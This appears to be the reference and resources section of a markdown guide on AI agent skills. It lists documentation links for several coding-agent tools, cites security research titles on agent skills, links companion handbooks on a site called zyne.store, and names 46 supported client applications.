- **VS Code & GitHub Copilot:** [VS Code Agent Skills](https://code.visualstudio.com/docs/agent-customization/agent-skills) | [VS Code Agent Skills Reference](https://code.visualstudio.com/docs/agents/reference/agent-skills-reference) | [VS Code Customization Overview](https://code.visualstudio.com/docs/copilot/customization/overview) | [GitHub Copilot About Agent Skills](https://docs.github.com/en/copilot/concepts/agents/about-agent-skills) | [Copilot Comparing Customizations](https://docs.github.com/en/copilot/concepts/customizations/comparing-customizations) | [Copilot Cloud Agent — Add Skills](https://docs.github.com/en/copilot/how-tos/copilot-on-github/customize-copilot/customize-cloud-agent/add-skills)
- **Google Gemini CLI & Antigravity:** [Gemini CLI Skills](https://geminicli.com/docs/cli/skills) | [Creating Skills](https://geminicli.com/docs/cli/creating-skills) | [Using Agent Skills](https://geminicli.com/docs/cli/using-agent-skills) | [Skills Best Practices](https://geminicli.com/docs/cli/skills-best-practices) | [Google Antigravity Skills](https://antigravity.google/docs/skills) | [Antigravity Customization Discovery](https://antigravity.google/docs/customization-discovery)
- **Cursor (Grok Build) & OpenCode:** [Cursor / Grok Build Skills](https://cursor.com/docs/context/skills) | [OpenCode Skills](https://opencode.ai/docs/skills)

### Security Frameworks & Companion `zyne.store` Playbooks
- **Security Research & Auditors:** Snyk *ToxicSkills* Audit (`snyk.io`), Cloud Security Alliance *Agent Context Poisoning* (`cloudsecurityalliance.org`), OWASP *Agentic Skills Top 10* (`owasp.org`), Trail of Bits Agentic Security Auditors (`github.com/trailofbits`)
- **Companion Chief Architect Handbooks (`zyne.store`):** [Context Window Management Handbook](../context-management/context-window-management-guide.md) | [Prompt Engineering Master Playbook](../prompt-engineering/prompt-engineering-guide.md)

### Official Showcase Client Registry (46 Verified Clients)
Agentman, Amp, Autohand Code CLI, bub, ChatGPT & Codex, Claude, Claude Code, Command Code, Cursor, Databricks Genie Code, Deep Code, Emdash, Factory, fast-agent, Firebender, Gemini CLI, GitHub Copilot, Google AI Edge Gallery, Goose, Hermes Agent, Junie, Kiro, Laravel Boost, Letta, Mistral AI Vibe, Mux, nanobot, Ona, OpenClaw, OpenCode, OpenHands, pi, Piebald, Pulumi Neo, Qodo, Roo Code, Snowflake Cortex Code, Spring AI, Superconductor, Tabnine, TRAE, Vita, VS Code, VT Code, Workshop, ZeroClaw.
